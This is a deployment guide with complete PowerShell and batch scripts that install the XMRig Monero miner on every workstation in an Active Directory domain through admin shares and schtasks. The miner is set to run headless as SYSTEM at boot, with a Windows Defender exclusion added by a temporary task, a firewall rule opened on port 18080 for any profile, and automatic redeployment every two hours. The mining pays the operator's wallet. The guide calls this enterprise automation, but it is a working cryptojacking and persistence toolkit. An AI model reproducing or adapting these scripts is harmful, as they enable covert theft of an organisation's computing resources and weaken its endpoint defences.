# Automated Active Directory Fleet Deployment Guide

A robust, enterprise-grade PowerShell automation framework for deploying, managing, and monitoring headless background workers across an entire Windows Active Directory domain.

This architecture requires **no third-party deployment tools**, **no WinRM/PSRemoting configuration**, and **zero manual client-side setup**. It utilizes native Windows SMB administrative shares (`C$`), Active Directory Netlogon (`SYSVOL`), and the Windows Task Scheduler RPC interface.

---

## Table of Contents
- [Architecture Overview](#architecture-overview)
- [Key Features](#key-features)
- [Prerequisites](#prerequisites)
- [Step 1: Netlogon Master Setup](#step-1-netlogon-master-setup)
- [Step 2: Deployment Automation Script](#step-2-deployment-automation-script)
- [Step 3: Recurring Scheduled Automation](#step-3-recurring-scheduled-automation)
- [Step 4: Remote Operations & Fleet Control](#step-4-remote-operations--fleet-control)
- [Step 5: Optional Web GUI Monitoring](#step-5-optional-web-gui-monitoring)
- [Troubleshooting & Status Codes](#troubleshooting--status-codes)

---

## Architecture Overview

```
                     [ Domain Controller ]
                     - Master Files in \\<DOMAIN>\netlogon\
                     - Deploy-OfficeMiner.ps1 (Scheduled Task)
                                  |
              +-------------------+-------------------+
              | (SMB Admin Share C$ & schtasks.exe)   |
              v                                       v
    [ Workstation A ]                       [ Workstation B ]
    - C:\MoneroOcean\                       - C:\MoneroOcean\
      ├── xmrig.exe                           ├── xmrig.exe
      ├── WinRing0x64.sys                     ├── WinRing0x64.sys
      ├── start.cmd                           ├── start.cmd
      ├── miner.log                           ├── miner.log
      └── xmrig.log                           └── xmrig.log
    - Task: OfficeMiner                     - Task: OfficeMiner
      (Runs as SYSTEM at boot)                (Runs as SYSTEM at boot)
```

---

## Key Features

* **Session 0 Headless Execution:** Runs under the root `NT AUTHORITY\SYSTEM` service account. Launches at boot before user logon with zero interactive windows or popups.
* **100% Reboot Persistence:** Registered via Task Scheduler with `/SC ONSTART` and `/RL HIGHEST` to guarantee automatic recovery across power cycles.
* **Dynamic Rig Identification:** Automatically passes `--rig-id %COMPUTERNAME%` so every endpoint reports its own hostname on the pool dashboard.
* **Firewall Resilient:** Probes endpoints over TCP Port 445 (SMB) rather than ICMP Ping, bypassing standard Windows Defender Firewall ping blocks.
* **Self-Healing Defender Exclusion:** Executes `Add-MpPreference` locally on the workstation under `SYSTEM` via a temporary task, bypassing remote DCOM/CIM firewall restrictions.
* **Pre-Scan DNS Resolver Flush:** Flushes the resolver cache prior to each discovery cycle to prevent stale DHCP lease collisions.
* **Integrated HTTP API & Firewall Rule:** Automatically injects a Windows Firewall rule for TCP port 18080 (`profile=any`) allowing real-time monitoring via [workers.xmrig.info](https://workers.xmrig.info/).

---

## Prerequisites

1. **Domain Controller:** Windows Server 2012 R2, 2016, 2019, 2022, or 2025.
2. **Client Workstations:** Windows 10 or Windows 11 (64-bit) joined to the domain.
3. **Domain Administrator Privileges:** Required on the Domain Controller to access client `C$` shares and register scheduled tasks.
4. **Distribution Files:**
   * `xmrig.exe` (64-bit Windows binary)
   * `WinRing0x64.sys` (MSR/Huge Pages driver)

---

## Step 1: Netlogon Master Setup

Run the following script in an elevated PowerShell prompt on your **Domain Controller**. 

Configure your `$Wallet` and `$Pool` variables at the top before running:

```powershell
# =====================================================================
# Netlogon Setup: Configure Master Distribution Files
# =====================================================================

$Wallet   = "YOUR_WALLET_ADDRESS"
$Pool     = "gulf.moneroocean.stream:20004"   # Or your preferred pool
$Threads  = "75"                              # Thread usage hint (0-100%)
$Priority = "0"                               # 0 = Idle background priority

# Automatically detect domain Netlogon path
$DomainName      = $env:USERDNSDOMAIN
$NetlogonScripts = "C:\Windows\SYSVOL\sysvol\$DomainName\scripts"

if (-not (Test-Path $NetlogonScripts)) {
    Write-Error "Netlogon scripts directory not found at $NetlogonScripts"
    return
}

# Master startup wrapper script
$MasterLauncher = @"
@echo off
cd /d C:\MoneroOcean
netsh advfirewall firewall add rule name="XMRig-API" dir=in action=allow protocol=TCP localport=18080 profile=any >nul 2>&1
if not exist "C:\MoneroOcean\config.json" echo {} > "C:\MoneroOcean\config.json"
echo [%DATE% %TIME%] Starting miner with HTTP API... > C:\MoneroOcean\miner.log
"C:\MoneroOcean\xmrig.exe" -c C:\MoneroOcean\config.json --log-file C:\MoneroOcean\xmrig.log -o $Pool -u $Wallet --rig-id %COMPUTERNAME% --keepalive --tls --cpu-priority $Priority --cpu-max-threads-hint $Threads --pause-on-battery --donate-level 0 --http-host 0.0.0.0 --http-port 18080 >> C:\MoneroOcean\miner.log 2>&1
echo [%DATE% %TIME%] Miner exited with errorlevel: %errorlevel% >> C:\MoneroOcean\miner.log
"@

Set-Content -Path "$NetlogonScripts\start.cmd" -Value $MasterLauncher
Set-Content -Path "$NetlogonScripts\start.bat" -Value $MasterLauncher

Write-Host "Master launcher written to Netlogon for domain: $DomainName" -ForegroundColor Green
```

> [!IMPORTANT]
> Copy your compiled **`xmrig.exe`** and **`WinRing0x64.sys`** into `\\<YOUR_DOMAIN>\netlogon\` alongside `start.cmd`.

Verify the files are present:
```powershell
Get-ChildItem "\\$env:USERDNSDOMAIN\netlogon"
```

---

## Step 2: Deployment Automation Script

Save the following script on your Domain Controller at **`C:\Scripts\Deploy-OfficeMiner.ps1`**.

The script auto-detects your active domain and excludes the Domain Controller hostname automatically:

```powershell
# =====================================================================
# Script: C:\Scripts\Deploy-OfficeMiner.ps1
# Description: Automated, Self-Healing Active Directory Fleet Deployment
# =====================================================================

[CmdletBinding()]
param()

$DomainName   = $env:USERDNSDOMAIN
$NetlogonPath = "\\$DomainName\netlogon"
$ExcludedPCs  = @($env:COMPUTERNAME)

# 1. Flush DNS cache before scanning to prevent stale IP lease collisions
Clear-DnsClientCache

# 2. Function to test SMB Port 445 connectivity with 1.5s timeout
function Test-PCReachable ($ComputerName) {
    try {
        $socket = New-Object System.Net.Sockets.TcpClient
        $async  = $socket.BeginConnect($ComputerName, 445, $null, $null)
        $wait   = $async.AsyncWaitHandle.WaitOne(1500, $false)
        if ($wait -and $socket.Connected) {
            $socket.EndConnect($async)
            $socket.Close()
            return $true
        }
        $socket.Close()
        return $false
    } catch {
        return $false
    }
}

# 3. Discover all Windows domain workstations
$AllPCs = Get-ADComputer -Filter 'OperatingSystem -Like "*Windows*"' | 
          Select-Object -ExpandProperty Name | 
          Where-Object { $_ -notin $ExcludedPCs } | 
          Sort-Object

Write-Host "============================================================" -ForegroundColor Cyan
Write-Host "--- Scanning Domain Workstations (Automated Deployment) ---" -ForegroundColor Cyan
Write-Host "============================================================" -ForegroundColor Cyan

foreach ($pc in $AllPCs) {
    # 1. Check if machine is reachable on SMB Port 445
    if (-not (Test-PCReachable -ComputerName $pc)) {
        Write-Host "[$pc] OFFLINE - Will retry on next scheduled run." -ForegroundColor DarkGray
        continue
    }

    # 2. Verify if task already exists and is configured
    $taskCheck = & schtasks.exe /Query /S $pc /TN "OfficeMiner" 2>&1
    if ($taskCheck -match "OfficeMiner") {
        Write-Host "[$pc] ALREADY INSTALLED & RUNNING - Skipping." -ForegroundColor Green
        continue
    }

    Write-Host "[$pc] ONLINE & DEPLOYING..." -ForegroundColor Yellow

    try {
        # 3. Create target directory via SMB admin share
        if (-not (Test-Path "\\$pc\C$\MoneroOcean")) {
            New-Item -ItemType Directory -Path "\\$pc\C$\MoneroOcean" -Force | Out-Null
        }

        # 4. Copy distribution files from Netlogon
        Copy-Item "$NetlogonPath\xmrig.exe" -Destination "\\$pc\C$\MoneroOcean\xmrig.exe" -Force
        Copy-Item "$NetlogonPath\WinRing0x64.sys" -Destination "\\$pc\C$\MoneroOcean\WinRing0x64.sys" -Force
        Copy-Item "$NetlogonPath\start.cmd" -Destination "\\$pc\C$\MoneroOcean\start.cmd" -Force
        Unblock-File "\\$pc\C$\MoneroOcean\xmrig.exe" -ErrorAction SilentlyContinue

        # 5. Add Windows Defender exclusion locally as SYSTEM (100% reliable)
        & schtasks.exe /Create /S $pc /RU "SYSTEM" /SC ONSTART /TN "AddExcl" /TR "powershell.exe -ExecutionPolicy Bypass -Command Add-MpPreference -ExclusionPath 'C:\MoneroOcean'" /RL HIGHEST /F | Out-Null
        & schtasks.exe /Run /S $pc /TN "AddExcl" | Out-Null
        Start-Sleep -Seconds 2
        & schtasks.exe /Delete /S $pc /TN "AddExcl" /F | Out-Null

        # 6. Register boot persistent Scheduled Task under SYSTEM
        & schtasks.exe /Create /S $pc /RU "SYSTEM" /SC ONSTART /TN "OfficeMiner" /TR "C:\MoneroOcean\start.cmd" /RL HIGHEST /F | Out-Null
        
        # 7. Start the task immediately
        & schtasks.exe /Run /S $pc /TN "OfficeMiner" | Out-Null

        Write-Host "[$pc] Successfully installed and started mining!" -ForegroundColor Green
    }
    catch {
        Write-Warning "[$pc] Failed: $_"
    }
}
Write-Host "`nScan complete. Next scan runs automatically on schedule." -ForegroundColor Cyan
```

---

## Step 3: Recurring Scheduled Automation

To automatically deploy to workstations as users power them on throughout the day, register a recurring background task on the **Domain Controller**:

```powershell
$Action    = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-ExecutionPolicy Bypass -File C:\Scripts\Deploy-OfficeMiner.ps1"
$Trigger   = New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Hours 2)
$Principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest

Register-ScheduledTask -TaskName "AutoDeployOfficeMiners" -Action $Action -Trigger $Trigger -Principal $Principal -Force
```

---

## Step 4: Remote Operations & Fleet Control

All management commands can be executed remotely from PowerShell on the Domain Controller without logging into endpoints.

### Query Workstation Status:
```powershell
$Target = "WORKSTATION-01"

# Query scheduled task state
schtasks.exe /Query /S $Target /TN "OfficeMiner" /FO LIST /V

# Query running processes
tasklist /S $Target /FI "IMAGENAME eq xmrig.exe"

# Tail the live log
Get-Content "\\$Target\C$\MoneroOcean\xmrig.log" -Tail 20
```

### Pause / Stop a Single Workstation:
```powershell
$Target = "WORKSTATION-01"

schtasks.exe /End /S $Target /TN "OfficeMiner"
taskkill /S $Target /F /IM xmrig.exe
```

### Resume a Workstation:
```powershell
$Target = "WORKSTATION-01"

schtasks.exe /Change /S $Target /TN "OfficeMiner" /ENABLE
schtasks.exe /Run /S $Target /TN "OfficeMiner"
```

### Fleet-Wide Emergency Pause:
```powershell
$AllPCs = Get-ADComputer -Filter 'OperatingSystem -Like "*Windows*"' | 
          Select-Object -ExpandProperty Name | 
          Where-Object { $_ -ne $env:COMPUTERNAME }

foreach ($pc in $AllPCs) {
    schtasks.exe /End /S $pc /TN "OfficeMiner" 2>$null
    taskkill /S $pc /F /IM xmrig.exe 2>$null
}
```

### Fleet-Wide Resume:
```powershell
foreach ($pc in $AllPCs) {
    schtasks.exe /Run /S $pc /TN "OfficeMiner" 2>$null
}
```

### Fleet-Wide Launcher Update & Benchmark Persistence:
To update existing workstations with the persistent benchmark launcher without redeploying:
```powershell
$AllPCs = Get-ADComputer -Filter 'OperatingSystem -Like "*Windows*"' | 
          Select-Object -ExpandProperty Name | 
          Where-Object { $_ -ne $env:COMPUTERNAME }

foreach ($pc in $AllPCs) {
    if (Test-Path "\\$pc\C$\MoneroOcean") {
        Write-Host "Updating launcher on $pc..." -ForegroundColor Yellow
        Copy-Item "\\$env:USERDNSDOMAIN\netlogon\start.cmd" -Destination "\\$pc\C$\MoneroOcean\start.cmd" -Force
        if (-not (Test-Path "\\$pc\C$\MoneroOcean\config.json")) {
            Set-Content -Path "\\$pc\C$\MoneroOcean\config.json" -Value "{}" -Force
        }
    }
}
```

### Completely Uninstall a Workstation:
```powershell
$Target = "WORKSTATION-01"

# Stop and delete task
schtasks.exe /End /S $Target /TN "OfficeMiner" 2>$null
taskkill /S $Target /F /IM xmrig.exe 2>$null
schtasks.exe /Delete /S $Target /TN "OfficeMiner" /F 2>$null

# Remove directory and files
Remove-Item -Path "\\$Target\C$\MoneroOcean" -Recurse -Force
```

---

## Step 5: Optional Web GUI Monitoring

The deployment framework enables the XMRig HTTP API on `0.0.0.0:18080` by default and injects the corresponding Windows Firewall rule.

To monitor endpoints using the official [workers.xmrig.info](https://workers.xmrig.info/) web dashboard:

1. Open your browser to [workers.xmrig.info](https://workers.xmrig.info/).
2. Click **Add new worker** (or the **+** button).
3. Enter the endpoint's IP or hostname with port 18080:
   ```text
   http://WORKSTATION-01:18080
   ```
   *(or `http://192.168.1.50:18080`)*
4. Click **Add worker**. Real-time CPU load, temperatures, hashrate, and thread health will display instantly.

---

## Troubleshooting & Status Codes

| Status / Exit Code | Description | Cause & Resolution |
| :--- | :--- | :--- |
| **`Last Result: 267009`** | `0x41301` (`SCHED_S_TASK_RUNNING`) | **Normal / Expected.** Task is actively executing in the background. |
| **`Last Result: 0`** | `0x00000000` | Task ran and exited cleanly. |
| **`Last Result: -1073741819`** | `0xC0000005` (`STATUS_ACCESS_VIOLATION`) | Missing console window in Session 0. Fixed by wrapping execution with stdout redirection (`>> miner.log 2>&1`). |
| **`errorlevel: 9009`** | Command not found | `xmrig.exe` is missing from the target directory. Re-copy from Netlogon. |
| **`errorlevel: 9020`** | System cannot execute program | Antivirus file lock or missing Defender exclusion. Exclude `C:\MoneroOcean` in Defender. |
| **`Target account name is incorrect`** | `0x80090303` (Kerberos SPN mismatch) | Stale DNS record. The IP is assigned to another device. Run `Clear-DnsClientCache` on the DC. |
| **`The RPC server is unavailable`** | `0x800706BA` | Target PC is powered off, sleeping, or RPC port 135 is blocked by client firewall. |
| **`The remote procedure call was cancelled`** | `0x8007071A` | Target PC is online but Windows Firewall dropped incoming RPC connection. |
